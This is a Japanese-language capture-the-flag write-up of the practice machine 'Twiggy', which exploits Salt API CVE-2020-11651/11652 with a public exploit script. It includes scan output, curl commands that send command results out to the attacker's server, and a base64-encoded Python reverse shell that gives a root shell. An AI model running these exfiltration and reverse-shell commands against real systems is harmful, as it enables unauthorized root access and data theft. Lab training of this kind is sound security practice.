# Twiggy

salt-api
cve-2020-11651
cve-2020-11652
https://www.exploit-db.com/exploits/48421

## recon

rustscan -a $R -- -sV

PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 61 OpenSSH 7.4 (protocol 2.0)
53/tcp   open  domain  syn-ack ttl 61 NLnet Labs NSD
80/tcp   open  http    syn-ack ttl 61 nginx 1.16.1
4505/tcp open  zmtp    syn-ack ttl 61 ZeroMQ ZMTP 2.0
4506/tcp open  zmtp    syn-ack ttl 61 ZeroMQ ZMTP 2.0
8000/tcp open  http    nginx 1.16.1


```
http://$R/
/search               (Status: 200) [Size: 6138]
/admin                (Status: 200) [Size: 4251]
/contact              (Status: 200) [Size: 7951]
/comment              (Status: 400) [Size: 0]
/blog                 (Status: 200) [Size: 6252]
/gallery              (Status: 200) [Size: 22187]
/about                (Status: 200) [Size: 6091]
/static               (Status: 403) [Size: 153]
/edit                 (Status: 200) [Size: 4250]
/.                    (Status: 200) [Size: 6927]
/rating               (Status: 400) [Size: 0]
/password_reset       (Status: 200) [Size: 3073]
```

```
http://$R:8000
/login                (Status: 200) [Size: 43]
/index                (Status: 200) [Size: 146]
/stats                (Status: 401) [Size: 753]
/logout               (Status: 500) [Size: 823]
/events               (Status: 401) [Size: 753]
/jobs                 (Status: 401) [Size: 753]
/run                  (Status: 200) [Size: 146]
/keys                 (Status: 401) [Size: 753]
/token                (Status: 200) [Size: 146]
/hook                 (Status: 401) [Size: 753]
```

```
http://$R:8000/

HTTP/1.1 200 OK
Server: nginx/1.16.1
Date: Sat, 16 May 2026 00:00:33 GMT
Content-Type: application/json
Content-Length: 146
Connection: keep-alive
Access-Control-Expose-Headers: GET, POST
Vary: Accept-Encoding
Allow: GET, HEAD, POST
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: *
X-Upstream: salt-api/3000-1

{"clients": ["local", "local_async", "local_batch", "local_subset", "runner", "runner_async", "ssh", "wheel", "wheel_async"], "return": "Welcome"}
```

`salt-api/3000-1` でググる。cveがみつかる。
https://www.exploit-db.com/exploits/48421

## exploit

ちなみに、このexploitはいくつかのライブラリを使っているので、
venvで、必要なものをあらかたインストール。

```
python -m venv ./venv
source ./venv/bin/activate

pip install .....
```

```
python ./48421.txt --master $R                                                              

[!] Please only use this script to verify you have correctly patched systems you have permission to access. Hit ^C to abort.
/home/banister/projects/oscp/pg-plactice/twiggy/venv/lib/python3.13/site-packages/salt/transport/client.py:28: DeprecationWarning: This module is deprecate
d. Please use salt.channel.client instead.
  warn_until(
[+] Checking salt-master (192.168.116.62:4506) status... ONLINE
[+] Checking if vulnerable to CVE-2020-11651... YES
[*] root key obtained: ESetO4U5zGl4KSxCmAcSSxuZ7eV4LqC1GaS+s2yTuXqhah/sq1Tdh/k7pT9mRq0IihgrezwtoCE=
/home/banister/projects/oscp/pg-plactice/twiggy/./48421.txt:364: DeprecationWarning: datetime.datetime.utcnow() is deprecated and scheduled for removal in 
a future version. Use timezone-aware objects to represent datetimes in UTC: datetime.datetime.now(datetime.UTC).
  jid = '{0:%Y%m%d%H%M%S%f}'.format(datetime.datetime.utcnow())
```
動いている。

kaliでwebサーバーを立てる
```
python -m http.server 80  
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

リモートコマンドを実行してみる
```
python ./48421.txt --master $R --exec "curl http://$L/hogehoge"

192.168.116.62 - - [20/May/2026 14:56:08] code 404, message File not found
192.168.116.62 - - [20/May/2026 14:56:08] "GET /hogehoge HTTP/1.1" 404 -
```
80のアウトバウンドは許可されている。

リモートコマンドの結果を受け取ってみる。
```
python ./48421.txt --master $R --exec "curl http://$L/\$(whoami | base64 -w0)"
192.168.116.62 - - [20/May/2026 14:59:14] "GET /cm9vdAo= HTTP/1.1" 404 -

echo cm9vdAo= | base64 -d                                               
root
```
rootで実行出ている。


ホルダを見てみる。

```
python ./48421.txt --master $R --exec "curl http://$L/\$(ls /root | base64 -w0)"

192.168.116.62 - - [20/May/2026 16:02:01] "GET /cHJvb2YudHh0Cg== HTTP/1.1" 404 -

echo cHJvb2YudHh0Cg== | base64 -d
proof.txt
```

ファイルの中身を見てみる
```
python ./48421.txt --master $R --exec "curl http://$L/\$(cat /root/proof.txt)"

192.168.116.62 - - [20/May/2026 16:04:22] "GET /202b0bb86d485987cc2d1a0085bf8634 HTTP/1.1" 404 -
```
これがフラグ。

## あとはお遊び（リバースシェル）

ペイロード
```python
import socket,os;s=socket.socket();s.connect(("192.168.45.160",80));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);os.system("bash -i")
```

base64に変換
```
echo 'import socket,os;s=socket.socket();s.connect(("192.168.45.160",80));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);os.system("
bash -i")' | base64
```

```base64
aW1wb3J0IHNvY2tldCxvcztzPXNvY2tldC5zb2NrZXQoKTtzLmNvbm5lY3QoKCIxOTIuMTY4LjQ1LjE2MCIsODApKTtvcy5kdXAyKHMuZmlsZW5vKCksMCk7b3MuZHVwMihzLmZpbGVubygpLDEpO29zLmR1cDIocy5maWxlbm8oKSwyKTtvcy5zeXN0ZW0oImJhc2ggLWkiKQo=
```

リバースシェルの獲得
ncで、80でリッスンしておく

```
python ./48421.txt --master $R --exec "echo aW1wb3J0IHNvY2tldCxvcztzPXNvY2tldC5zb2NrZXQoKTtzLmNvbm5lY3QoKCIxOTIuMTY4LjQ1LjE2MCIsODApKTtvcy5kdXAyKHMuZmlsZW5vKCksMCk7b3MuZHVwMihzLmZpbGVubygpLDEpO29zLmR1cDIocy5maWxlbm8oKSwyKTtvcy5zeXN0ZW0oImJhc2ggLWkiKQo= | base64 -d | python"
```

```bash(nc -lvnp 80)
connect to [192.168.45.160] from (UNKNOWN) [192.168.116.62] 50364
bash: no job control in this shell
[root@twiggy root]# ls
ls
proof.txt
[root@twiggy root]# 
```

## Tag
twiggy,salt-api,cve-2020-11651,cve-2020-11652
